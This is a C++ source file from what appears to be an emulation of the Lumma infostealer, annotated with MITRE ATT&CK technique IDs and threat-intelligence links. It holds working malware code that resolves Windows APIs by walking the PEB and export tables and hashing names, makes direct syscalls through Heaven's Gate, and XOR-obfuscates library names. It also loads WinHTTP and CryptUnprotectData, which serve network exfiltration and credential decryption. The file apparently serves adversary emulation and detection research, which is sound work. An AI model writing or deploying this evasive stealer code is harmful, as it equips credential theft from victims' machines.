/*
 * This file implements functionality for dynamically resolving required API functions
 */

#include "functions.hpp"
#include "xor_obfuscation.hpp"

#include <iostream>

gatekeeper::ssn_table g_ssn_table(gatekeeper::create_ssn_table_pic);

/*
 * GetModuleFromPEB:
 *      About:
 *          Iterates through modules listed in the provided process environment block and returns the
 *          module whose hashed name matches the target module hash.
 *      Result:
 *          HMODULE for target module on success, NULL otherwise.
 *      MITRE ATT&CK Techniques:
 *          T1027.007: Obfuscated Files or Information: Dynamic API Resolution
 *      CTI:
 *          https://securityscorecard.com/wp-content/uploads/2024/01/Whitepaper-Revisiting-Heavens-Gate-With-Lumma-Stealer.pdf
 *          https://www.trellix.com/blogs/research/a-deep-dive-into-the-latest-version-of-lumma-infostealer/
 */
HMODULE GetModuleFromPEB(PPEB peb, gatekeeper::module_hash target) {
    PLIST_ENTRY list = &peb->Ldr->InLoadOrderModuleList;
    for (PLIST_ENTRY next = list->Flink; next != list; next = next->Flink) {
        auto module_entry = reinterpret_cast<PLDR_DATA_TABLE_ENTRY>(next);
        auto name = *reinterpret_cast<gatekeeper::unicode_string*>(&module_entry->BaseDllName);
        
        if (target != name) {
            continue;
        }

        uintptr_t base = reinterpret_cast<uintptr_t>(module_entry->DllBase);
        auto dos = reinterpret_cast<PIMAGE_DOS_HEADER>(base);
        auto nt = reinterpret_cast<PIMAGE_NT_HEADERS32>(base + dos->e_lfanew);

        if (nt->OptionalHeader.Magic == IMAGE_NT_OPTIONAL_HDR32_MAGIC) {
            return reinterpret_cast<HMODULE>(base);
        }
    }

    return reinterpret_cast<HMODULE>(NULL);
}

/*
 * GetExportFromModule:
 *      About:
 *          Iterates through functions exports in h_module and returns the function pointer
 *          to the function whose hash matches the target gatekeeper::export_hash.
 *          If no such function exists, returns NULL.
 *      Result:
 *          FARPROC for target function on success, NULL otherwise.
 *      MITRE ATT&CK Techniques:
 *          T1027.007: Obfuscated Files or Information: Dynamic API Resolution
 *      CTI:
 *          https://securityscorecard.com/wp-content/uploads/2024/01/Whitepaper-Revisiting-Heavens-Gate-With-Lumma-Stealer.pdf
 *          https://www.trellix.com/blogs/research/a-deep-dive-into-the-latest-version-of-lumma-infostealer/
 */
FARPROC GetExportFromModule(HMODULE h_module, gatekeeper::export_hash target) {
    uintptr_t base = reinterpret_cast<uintptr_t>(h_module);
    auto dos = reinterpret_cast<PIMAGE_DOS_HEADER>(base);
    auto nt  = reinterpret_cast<PIMAGE_NT_HEADERS32>(base + dos->e_lfanew);
    auto dir = nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_EXPORT];

    if (dos->e_magic != IMAGE_DOS_SIGNATURE) {
        return NULL;
    }
    if (nt->OptionalHeader.Magic != IMAGE_NT_OPTIONAL_HDR32_MAGIC) {
        return NULL;
    }
    if (nt->Signature != IMAGE_NT_SIGNATURE) {
        return NULL;
    }

    // Verify image is a DLL
    if ((nt->FileHeader.Characteristics & IMAGE_FILE_DLL) != IMAGE_FILE_DLL) {
        return NULL;
    }

    if (dir.VirtualAddress == 0) {
        return NULL;
    } else if (dir.Size == 0) {
        return NULL;
    }

    auto exports   = reinterpret_cast<PIMAGE_EXPORT_DIRECTORY>(base + dir.VirtualAddress);
    auto names     = reinterpret_cast<uint32_t*>(base + exports->AddressOfNames);
    auto ordinals  = reinterpret_cast<uint16_t*>(base + exports->AddressOfNameOrdinals);
    auto functions = reinterpret_cast<uint32_t*>(base + exports->AddressOfFunctions);
    
    for (uint32_t i = 0; i < exports->NumberOfNames; ++i) {
        auto name = reinterpret_cast<const char*>(base + names[i]);
        
        if (target == name) {
            return reinterpret_cast<FARPROC>(base + functions[ordinals[i]]);
        }
    }

    return NULL;
}

/*
 * FetchFunctions:
 *      About:
 *          Dynamically resolves functions used in core infostealer capabilities.
 *          Nt/Zw functions are resolved using the syscall table for Heaven's Gate.
 *          Modules other than kernel32 and ntdll are loaded using LoadLibraryW,
 *          and functions not used in Heaven's Gate are dynamically resolved using
 *          the GetExportFromModule helper function.
 *      Result:
 *          ERROR_SUCCESS on success, otherwise error code.
 *      MITRE ATT&CK Techniques:
 *          T1027.007: Obfuscated Files or Information: Dynamic API Resolution
 *      CTI:
 *          https://www.microsoft.com/en-us/security/blog/2025/05/21/lumma-stealer-breaking-down-the-delivery-techniques-and-capabilities-of-a-prolific-infostealer/
 *          https://securityscorecard.com/wp-content/uploads/2024/01/Whitepaper-Revisiting-Heavens-Gate-With-Lumma-Stealer.pdf
 *          https://www.trellix.com/blogs/research/a-deep-dive-into-the-latest-version-of-lumma-infostealer/
 */
DWORD FetchFunctions(func_pointers* fp) {
    /* Syscalls */

    if (!g_ssn_table) {
        return g_ssn_table.error();
    }

    gatekeeper::initalize_syscall_stub(gatekeeper::direct_syscall_pic);

    fp->fp_ZwCreateFile = g_ssn_table["ZwCreateFile"];
    if (!fp->fp_ZwCreateFile) {
        return FAIL_GET_ZWCREATEFILE;
    }

    fp->fp_ZwDelayExecution = g_ssn_table["ZwDelayExecution"];
    if (!fp->fp_ZwDelayExecution) {
        return FAIL_GET_ZwDelayExecution;
    }

    fp->fp_ZwQueryInformationFile = g_ssn_table["ZwQueryInformationFile"];
    if (!fp->fp_ZwQueryInformationFile) {
        return FAIL_GET_ZwQueryInformationFile;
    }

    fp->fp_ZwSetInformationFile = g_ssn_table["ZwSetInformationFile"];
    if (!fp->fp_ZwSetInformationFile) {
        return FAIL_GET_ZwSetInformationFile;
    }

    fp->fp_ZwClose = g_ssn_table["ZwClose"];
    if (!fp->fp_ZwClose) {
        return FAIL_GET_ZwClose;
    }

    fp->fp_ZwFlushBuffersFile = g_ssn_table["ZwFlushBuffersFile"];
    if (!(fp->fp_ZwFlushBuffersFile)) {
        return FAIL_GET_ZwFlushBuffersFile;
    }

    fp->fp_ZwWriteFile = g_ssn_table["ZwWriteFile"];
    if (!fp->fp_ZwWriteFile) {
        return FAIL_GET_ZWWRITEFILE;
    }

    fp->fp_ZwQueryDirectoryFile = g_ssn_table["ZwQueryDirectoryFile"];
    if (!fp->fp_ZwQueryDirectoryFile) {
        return FAIL_GET_ZwQueryDirectoryFile;
    }

    fp->fp_ZwReadFile = g_ssn_table["ZwReadFile"];
    if (!fp->fp_ZwReadFile) {
        return FAIL_GET_ZwReadFile;
    }

    fp->fp_ZwDeleteFile = g_ssn_table["ZwDeleteFile"];
    if (!fp->fp_ZwDeleteFile) {
        return FAIL_GET_ZWDELETEFILE;
    }

    fp->fp_ZwQuerySystemTime = g_ssn_table["ZwQuerySystemTime"];
    if (!(fp->fp_ZwQuerySystemTime)) {
        return FAIL_GET_ZwQuerySystemTime;
    }

    fp->fp_ZwAllocateVirtualMemory = g_ssn_table["ZwAllocateVirtualMemory"];
    if (!(fp->fp_ZwAllocateVirtualMemory)) {
        return FAIL_GET_ZwAllocateVirtualMemory;
    }

    fp->fp_ZwFreeVirtualMemory = g_ssn_table["ZwFreeVirtualMemory"];
    if (!(fp->fp_ZwFreeVirtualMemory)) {
        return FAIL_GET_ZwFreeVirtualMemory;
    }

    /* Remaining dynamically imported functions from modules */
    PPEB peb = NtCurrentPeb();

    // Get kernel32 and ntdll HMODULE from PEB
    fp->h_kernel32 = GetModuleFromPEB(peb, L"kernel32.dll");
    if (!fp->h_kernel32) {
        return FAIL_GET_KERNEL32;
    }

    fp->h_ntdll = GetModuleFromPEB(peb, L"ntdll.dll");;
    if (!fp->h_ntdll) {
        return FAIL_GET_NTDLL;
    }

    // Dynamically load remaining required libraries
    fp->fp_LoadLibraryW = reinterpret_cast<LoadLibraryW_t>(GetExportFromModule(fp->h_kernel32, "LoadLibraryW"));
    if (!fp->fp_LoadLibraryW) {
        return FAIL_GET_LOADLIBRARYW;
    }

    fp->h_user32 = fp->fp_LoadLibraryW(XOR_WIDE_LIT(L"user32.dll"));
    if (!fp->h_user32) {
        return FAIL_LOAD_USER32;
    }

    fp->h_bcrypt = fp->fp_LoadLibraryW(XOR_WIDE_LIT(L"bcrypt.dll"));
    if (!fp->h_bcrypt) {
        return FAIL_LOAD_BCRYPT;
    }

    fp->h_winhttp = fp->fp_LoadLibraryW(XOR_WIDE_LIT(L"winhttp.dll"));
    if (!fp->h_winhttp) {
        return FAIL_LOAD_WINHTTP;
    }

    fp->h_crypt32 = fp->fp_LoadLibraryW(XOR_WIDE_LIT(L"crypt32.dll"));
    if (!fp->h_crypt32) {
        return FAIL_LOAD_CRYPT32;
    }

    // kernel32.HeapAlloc is forwarded to ntdll.RtlAllocateHeap
    fp->fp_HeapAlloc = reinterpret_cast<HeapAlloc_t>(GetExportFromModule(fp->h_ntdll, "RtlAllocateHeap"));
    if (!(fp->fp_HeapAlloc)) {
        return FAIL_GET_HEAPALLOC;
    }

    fp->fp_HeapCreate = reinterpret_cast<HeapCreate_t>(GetExportFromModule(fp->h_kernel32, "HeapCreate"));
    if (!(fp->fp_HeapCreate)) {
        return FAIL_GET_HEAPCREATE;
    }

    fp->fp_HeapDestroy = reinterpret_cast<HeapDestroy_t>(GetExportFromModule(fp->h_kernel32, "HeapDestroy"));
    if (!(fp->fp_HeapDestroy)) {
        return FAIL_GET_HEAPDESTROY;
    }

    fp->fp_HeapFree = reinterpret_cast<HeapFree_t>(GetExportFromModule(fp->h_kernel32, "HeapFree"));
    if (!(fp->fp_HeapFree)) {
        return FAIL_GET_HEAPFREE;
    }

    fp->fp_GetLastError = reinterpret_cast<GetLastError_t>(GetExportFromModule(fp->h_kernel32, "GetLastError"));
    if (!(fp->fp_GetLastError)) {
        return FAIL_GET_GETLASTERROR;
    }

    fp->fp_RtlNtStatusToDosError = reinterpret_cast<RtlNtStatusToDosError_t>(GetExportFromModule(fp->h_ntdll, "RtlNtStatusToDosError"));
    if (!(fp->fp_RtlNtStatusToDosError)) {
        return FAIL_GET_RtlNtStatusToDosError;
    }

    fp->fp_vsnprintf = reinterpret_cast<vsnprintf_t>(GetExportFromModule(fp->h_ntdll, "_vsnprintf"));
    if (!(fp->fp_vsnprintf)) {
        return FAIL_GET_VSNPRINTF;
    }

    fp->fp_snprintf = reinterpret_cast<snprintf_t>(GetExportFromModule(fp->h_ntdll, "_snprintf"));
    if (!(fp->fp_snprintf)) {
        return FAIL_GET_SNPRINTF;
    }

    fp->fp_GetSystemTime = reinterpret_cast<GetSystemTime_t>(GetExportFromModule(fp->h_kernel32, "GetSystemTime"));
    if (!(fp->fp_GetSystemTime)) {
        return FAIL_GET_GETSYSTEMTIME;
    }

    fp->fp_BCryptGenRandom = reinterpret_cast<BCryptGenRandom_t>(GetExportFromModule(fp->h_bcrypt, "BCryptGenRandom"));
    if (!(fp->fp_BCryptGenRandom)) {
        return FAIL_GET_BCRYPTGENRANDOM;
    }

    fp->fp_GetCursorPos = reinterpret_cast<GetCursorPos_t>(GetExportFromModule(fp->h_user32, "GetCursorPos"));
    if (!(fp->fp_GetCursorPos)) {
        return FAIL_GET_GETCURSORPOS;
    }

    fp->fp_RtlGetCurrentDirectory_U = reinterpret_cast<RtlGetCurrentDirectory_U_t>(GetExportFromModule(fp->h_ntdll, "RtlGetCurrentDirectory_U"));
    if (!(fp->fp_RtlGetCurrentDirectory_U)) {
        return FAIL_GET_RtlGetCurrentDirectory_U;
    }

    fp->fp_ExpandEnvironmentStringsW = reinterpret_cast<ExpandEnvironmentStringsW_t>(GetExportFromModule(fp->h_kernel32, "ExpandEnvironmentStringsW"));
    if (!(fp->fp_ExpandEnvironmentStringsW)) {
        return FAIL_GET_EXPANDENVIRONMENTSTRINGSW;
    }

    fp->fp_FileTimeToDosDateTime = reinterpret_cast<FileTimeToDosDateTime_t>(GetExportFromModule(fp->h_kernel32, "FileTimeToDosDateTime"));
    if (!(fp->fp_FileTimeToDosDateTime)) {
        return FAIL_GET_FileTimeToDosDateTime;
    }

    fp->fp_LocalFree = reinterpret_cast<LocalFree_t>(GetExportFromModule(fp->h_kernel32, "LocalFree"));
    if (!(fp->fp_LocalFree)) {
        return FAIL_GET_LOCALFREE;
    }

    fp->fp_WinHttpOpen = reinterpret_cast<WinHttpOpen_t>(GetExportFromModule(fp->h_winhttp, "WinHttpOpen"));
    if (!(fp->fp_WinHttpOpen)) {
        return FAIL_GET_WINHTTPOPEN;
    }

    fp->fp_WinHttpConnect = reinterpret_cast<WinHttpConnect_t>(GetExportFromModule(fp->h_winhttp, "WinHttpConnect"));
    if (!(fp->fp_WinHttpConnect)) {
        return FAIL_GET_WINHTTPCONNECT;
    }

    fp->fp_WinHttpOpenRequest = reinterpret_cast<WinHttpOpenRequest_t>(GetExportFromModule(fp->h_winhttp, "WinHttpOpenRequest"));
    if (!(fp->fp_WinHttpOpenRequest)) {
        return FAIL_GET_WINHTTPOPENREQUEST;
    }

    fp->fp_WinHttpAddRequestHeaders = reinterpret_cast<WinHttpAddRequestHeaders_t>(GetExportFromModule(fp->h_winhttp, "WinHttpAddRequestHeaders"));
    if (!(fp->fp_WinHttpAddRequestHeaders)) {
        return FAIL_GET_WINHTTPADDREQUESTHEADERS;
    }

    fp->fp_WinHttpSendRequest = reinterpret_cast<WinHttpSendRequest_t>(GetExportFromModule(fp->h_winhttp, "WinHttpSendRequest"));
    if (!(fp->fp_WinHttpSendRequest)) {
        return FAIL_GET_WINHTTPSENDREQUEST;
    }

    fp->fp_WinHttpReceiveResponse = reinterpret_cast<WinHttpReceiveResponse_t>(GetExportFromModule(fp->h_winhttp, "WinHttpReceiveResponse"));
    if (!(fp->fp_WinHttpReceiveResponse)) {
        return FAIL_GET_WINHTTPRECEIVERESPONSE;
    }

    fp->fp_WinHttpCloseHandle = reinterpret_cast<WinHttpCloseHandle_t>(GetExportFromModule(fp->h_winhttp, "WinHttpCloseHandle"));
    if (!(fp->fp_WinHttpCloseHandle)) {
        return FAIL_GET_WINHTTPCLOSEHANDLE;
    }

    fp->fp_WinHttpQueryDataAvailable = reinterpret_cast<WinHttpQueryDataAvailable_t>(GetExportFromModule(fp->h_winhttp, "WinHttpQueryDataAvailable"));
    if (!(fp->fp_WinHttpQueryDataAvailable)) {
        return FAIL_GET_WINHTTPQUERYDATAAVAILABLE;
    }

    fp->fp_WinHttpReadData = reinterpret_cast<WinHttpReadData_t>(GetExportFromModule(fp->h_winhttp, "WinHttpReadData"));
    if (!(fp->fp_WinHttpReadData)) {
        return FAIL_GET_WINHTTPREADDATA;
    }

    fp->fp_WinHttpQueryHeaders = reinterpret_cast<WinHttpQueryHeaders_t>(GetExportFromModule(fp->h_winhttp, "WinHttpQueryHeaders"));
    if (!(fp->fp_WinHttpQueryHeaders)) {
        return FAIL_GET_WINHTTPQUERYHEADERS;
    }

    fp->fp_WinHttpQueryOption = reinterpret_cast<WinHttpQueryOption_t>(GetExportFromModule(fp->h_winhttp, "WinHttpQueryOption"));
    if (!(fp->fp_WinHttpQueryOption)) {
        return FAIL_GET_WINHTTPQUERYOPTION;
    }

    fp->fp_WinHttpSetOption = reinterpret_cast<WinHttpSetOption_t>(GetExportFromModule(fp->h_winhttp, "WinHttpSetOption"));
    if (!(fp->fp_WinHttpSetOption)) {
        return FAIL_GET_WINHTTPSETOPTION;
    }

    fp->fp_CryptStringToBinaryA = reinterpret_cast<CryptStringToBinaryA_t>(GetExportFromModule(fp->h_crypt32, "CryptStringToBinaryA"));
    if (!(fp->fp_CryptStringToBinaryA)) {
        return FAIL_GET_CRYPTSTRINGTOBINARYA;
    }

    fp->fp_CryptUnprotectData = reinterpret_cast<CryptUnprotectData_t>(GetExportFromModule(fp->h_crypt32, "CryptUnprotectData"));
    if (!(fp->fp_CryptUnprotectData)) {
        return FAIL_GET_CRYPTUNPROTECTDATA;
    }

    return ERROR_SUCCESS;
}